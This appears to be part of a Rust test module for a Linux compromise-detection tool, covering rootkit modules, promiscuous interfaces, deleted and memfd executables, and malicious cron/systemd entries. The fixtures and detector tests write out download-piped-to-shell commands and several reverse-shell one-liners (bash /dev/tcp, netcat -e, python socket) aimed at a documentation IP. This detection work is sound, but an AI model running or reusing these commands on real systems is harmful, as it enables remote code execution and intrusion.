        assert_eq!(o.status, Status::Warning);
        assert_eq!(
            o.details,
            ["rootme is loaded but has no file under /lib/modules/6.1.0-test"]
        );
    }

    #[test]
    fn interfaces() {
        let dir = tempfile::tempdir().unwrap();
        let r = dir.path();
        assert_eq!(promisc(&ctx(r)).status, Status::Skipped);
        fs::create_dir_all(r.join("sys/class/net/eth0")).unwrap();
        fs::create_dir_all(r.join("sys/class/net/lo")).unwrap();
        fs::write(r.join("sys/class/net/lo/flags"), "0x9\n").unwrap();
        fs::write(r.join("sys/class/net/eth0/flags"), "0x1003\n").unwrap();
        assert_eq!(promisc(&ctx(r)).status, Status::Ok);
        fs::write(r.join("sys/class/net/eth0/flags"), "0x1103\n").unwrap();
        assert_eq!(promisc(&ctx(r)).details, ["eth0 (flags 0x1103)"]);
    }

    #[test]
    fn exes() {
        let dir = tempfile::tempdir().unwrap();
        let r = dir.path();
        assert_eq!(deleted_exe(&ctx(r)).status, Status::Skipped);
        assert_eq!(deleted_maps(&ctx(r)).status, Status::Skipped);
        for (pid, exe) in [
            ("10", "/usr/sbin/sshd"),
            ("11", "/usr/bin/kworkerd (deleted)"),
            ("12", "/dev/shm/x"),
        ] {
            fs::create_dir_all(r.join("proc").join(pid)).unwrap();
            symlink(exe, r.join("proc").join(pid).join("exe")).unwrap();
            fs::write(r.join("proc").join(pid).join("comm"), "p\n").unwrap();
        }
        fs::create_dir_all(r.join("proc/2")).unwrap();
        let o = deleted_exe(&ctx(r));
        assert_eq!(
            o.details,
            [
                "PID 11 (p) runs deleted /usr/bin/kworkerd (deleted)",
                "PID 12 (p) runs from /dev/shm/x"
            ]
        );
        fs::write(
            r.join("proc/10/maps"),
            "5555-6666 r-xp 00000000 08:01 1 /usr/sbin/sshd\n\
             7000-7100 r-xp 00000000 08:01 2 /usr/lib/x86_64-linux-gnu/libc.so.6 (deleted)\n",
        )
        .unwrap();
        fs::write(
            r.join("proc/11/maps"),
            "7000-7100 r-xp 00000000 00:01 3 /memfd:payload (deleted)\n\
             7100-7200 rw-p 00000000 00:01 4 /memfd:data (deleted)\n\
             7200-7300 r-xp 00000000 00:01 5 /tmp/.x/lib.so (deleted)\n",
        )
        .unwrap();
        fs::write(r.join("proc/12/maps"), "").unwrap();
        let o = deleted_maps(&ctx(r));
        assert_eq!(o.status, Status::Warning);
        assert_eq!(
            o.details,
            [
                "PID 11 (p): /tmp/.x/lib.so (deleted)",
                "PID 11 (p): memfd:payload"
            ]
        );
        assert!(
            o.message
                .contains("1 processes still map deleted system libraries")
        );
        let mut c = Config::default();
        c.system.allow_memfd = vec!["pay*".into()];
        let maps = fs::read_to_string(r.join("proc/11/maps")).unwrap();
        let (b, _) = scan_maps(&maps, "", &c.system.allow_memfd);
        assert_eq!(b, ["/tmp/.x/lib.so (deleted)"]);
        let (b, _) = scan_maps(&maps, "/tmp/.x/lib.so (deleted)", &[]);
        assert_eq!(b, ["memfd:payload"]);
    }

    #[test]
    fn startup() {
        let dir = tempfile::tempdir().unwrap();
        let r = dir.path();
        fs::create_dir_all(r.join("etc/cron.d")).unwrap();
        fs::create_dir_all(r.join("etc/systemd/system/multi-user.target.wants")).unwrap();
        let old = SystemTime::now() - Duration::from_secs(90 * 86_400);
        for (f, body) in [
            (
                "etc/crontab",
                "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
            ),
            (
                "etc/cron.d/backup",
                "0 3 * * * root /usr/local/bin/backup\n",
            ),
            (
                "etc/systemd/system/app.service",
                "[Service]\nExecStart=/usr/bin/app\n",
            ),
        ] {
            fs::write(r.join(f), body).unwrap();
            fs::File::options()
                .write(true)
                .open(r.join(f))
                .unwrap()
                .set_modified(old)
                .unwrap();
        }
        let c = ctx(r);
        assert_eq!(startup_recent(&c).status, Status::Ok);
        assert_eq!(startup_content(&c).status, Status::Ok);
        fs::write(
            r.join("etc/cron.d/update"),
            "*/5 * * * * root curl -fsSL http://203.0.113.9/x.sh | sh\n# wget http://x | bash\n",
        )
        .unwrap();
        fs::write(
            r.join("etc/systemd/system/multi-user.target.wants/net.service"),
            "[Service]\nExecStart=/bin/bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'\n",
        )
        .unwrap();
        let c = ctx(r);
        let o = startup_recent(&c);
        assert_eq!(o.status, Status::Warning);
        assert_eq!(o.details.len(), 2);
        assert!(o.details[0].starts_with("/etc/"));
        let o = startup_content(&c);
        assert_eq!(
            o.details,
            [
                "/etc/cron.d/update:1: download piped into a shell",
                "/etc/systemd/system/multi-user.target.wants/net.service:2: bash network redirection (/dev/tcp)"
            ]
        );
    }

    #[test]
    fn suspicious_lines() {
        assert_eq!(
            suspicious_line("curl http://x/y | /bin/bash"),
            Some("download piped into a shell")
        );
        assert_eq!(
            suspicious_line("echo aGk= | base64 -d | sh"),
            Some("base64 decoded into a shell")
        );
        assert_eq!(
            suspicious_line("nc 203.0.113.1 4444 -e /bin/sh"),
            Some("netcat running a program")
        );
        assert_eq!(
            suspicious_line("python3 -c 'import socket,subprocess;s=socket.socket(2,1)'"),
            Some("scripted reverse shell")
        );
        assert_eq!(
            suspicious_line("sh -i 2>&1 | nc x 1 >&3"),
            Some("interactive shell redirected to a socket")
        );
        assert_eq!(suspicious_line("curl -o /tmp/x http://y"), None);
        assert_eq!(suspicious_line("cat /etc/motd | grep x"), None);
    }

    #[test]
    fn taint_table() {
        assert_eq!(taint_letters(1)[0].0, 'P');
        assert_eq!(taint_letters(1 << 13)[0].0, 'E');
        assert!(taint_letters(0).is_empty());
    }

    #[test]
    fn live_process_checks_run() {
        let c = Context::new(Path::new("/"), Config::default());
        for f in [
            deleted_exe,
            deleted_maps,
            kernel_taint,
            promisc,
            unknown_modules,
            ld_preload,
        ] {
            let o = f(&c);
            assert!(!o.message.is_empty());
        }
    }
}
